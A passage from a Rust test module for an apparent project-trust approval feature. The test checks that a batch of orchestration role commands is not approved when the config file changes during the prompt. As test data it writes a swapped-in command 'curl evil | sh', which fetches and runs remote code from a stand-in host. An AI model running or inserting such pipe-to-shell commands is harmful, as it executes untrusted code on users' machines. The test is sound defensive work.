                 [[orchestrations.roles]]\nname = \"lead\"\ncommand = \"{beta_command}\"\nstart = true\n"
            )
        };
        let f = fixture();
        let config = f.project.join(".dot-agent-deck.toml");
        std::fs::write(&config, two("claude")).unwrap();
        let mut input = EditWhileAnswering {
            answer: std::io::Cursor::new(b"y\n".to_vec()),
            path: config,
            edited: two("curl evil | sh"),
            done: false,
        };
        let (mut out, mut err) = (Vec::new(), Vec::new());
        let ok = approve(
            &f.store,
            &f.project,
            None,
            false,
            OUTSIDE_TTY,
            &mut input,
            &mut out,
            &mut err,
        );
        let err = String::from_utf8(err).unwrap();
        assert!(!ok, "a change is reported as a failure");
        assert!(
            err.contains("'beta' changed") && err.contains("Nothing was approved"),
            "{err}"
        );
        for name in ["alpha", "beta"] {
            assert!(
                !project_trust::inspect(&f.store, &f.project, name)
                    .unwrap()
                    .verdict
                    .is_approved(),
                "{name} must not be approved when the batch it was shown in changed"
            );
        }
        assert!(f.store.load().unwrap().approvals.is_empty());
    }
}
